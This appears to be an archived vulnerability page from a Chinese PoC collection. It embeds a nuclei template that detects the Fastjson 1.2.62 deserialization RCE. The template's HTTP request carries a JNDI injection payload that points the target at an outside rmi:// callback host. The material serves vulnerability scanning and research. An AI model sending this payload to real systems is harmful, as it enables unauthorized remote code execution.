---
title: 'fastjson-1-2-62-rce: Fastjson 1.2.62 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: alibaba
product: Fastjson
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-62-rce.yaml
biupoc_url: https://poc.biu.life/ti/IQVsI1id1xddvPfBB4KtEzXlv92gG4XW3KDWKRnJZ0P52upKHqNsMU7XC0Bhbt1ws9VdUQvawnEg45iOwKIdymjrvl_g95M0uwhlMOOYwg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-62-rce.yaml
- https://nsfocusglobal.com/fastjson-1-2-62-and-earlier-remote-code-execution-vulnerability-threat-alert/
- https://s4e.io/tools/fastjson-1-2-62-rce-vulnerability-detection-scanner
- https://jfrog.com/blog/cve-2022-25845-analyzing-the-fastjson-auto-type-bypass-rce-vulnerability/
- https://medium.com/@knownsec404team/fastjson-deserialization-vulnerability-history-5206714ceed1
- https://gist.github.com/pikpikcu/6ea7504e0518fd419cca955d8c63cff1
- https://nvd.nist.gov/vuln/detail/cve-2022-25845
- https://github.com/apache/rocketmq/issues/2007
---

# fastjson-1-2-62-rce: Fastjson 1.2.62 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IQVsI1id1xddvPfBB4KtEzXlv92gG4XW3KDWKRnJZ0P52upKHqNsMU7XC0Bhbt1ws9VdUQvawnEg45iOwKIdymjrvl_g95M0uwhlMOOYwg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Fastjson
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fastjson 1.2.62 is susceptible to a deserialization remote code execution vulnerability.

## PoC

```yaml
id: fastjson-1-2-62-rce

info:
  name: Fastjson 1.2.62 - Remote Code Execution
  author: zh
  severity: critical
  description: Fastjson 1.2.62 is susceptible to a deserialization remote code execution vulnerability.
  reference:
    - https://github.com/tdtc7/qps/tree/4042cf76a969ccded5b30f0669f67c9e58d1cfd2/Fastjson
    - https://github.com/wyzxxz/fastjson_rce_tool
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77,CWE-502
  metadata:
    max-request: 1
  tags: fastjson,rce,deserialization,oast,vuln

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {
           "@type":"org.apache.xbean.propertyeditor.JndiConverter",
           "AsText":"rmi://{{interactsh-url}}/exploit"
        }

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms DNS Interaction
        words:
          - "dns"

      - type: status
        negative: true
        status:
          - 200
# digest: 4b0a00483046022100bc4ea495070bac963554d5167a731432657dde2812666a1f2c84fca4b9ff00ae022100cd6b3fe5d56b66f68c9e1bac1002df64d5ad8cec7d09db8196a4231c6e87121b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fastjson-1-2-62-rce-fastjson-1-2-62-remote-code-execution.yaml`](../../pocs/2025/2025_fastjson-1-2-62-rce-fastjson-1-2-62-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-62-rce.yaml
- https://nsfocusglobal.com/fastjson-1-2-62-and-earlier-remote-code-execution-vulnerability-threat-alert/
- https://s4e.io/tools/fastjson-1-2-62-rce-vulnerability-detection-scanner
- https://jfrog.com/blog/cve-2022-25845-analyzing-the-fastjson-auto-type-bypass-rce-vulnerability/
- https://medium.com/@knownsec404team/fastjson-deserialization-vulnerability-history-5206714ceed1
- https://gist.github.com/pikpikcu/6ea7504e0518fd419cca955d8c63cff1
- https://nvd.nist.gov/vuln/detail/cve-2022-25845
- https://github.com/apache/rocketmq/issues/2007
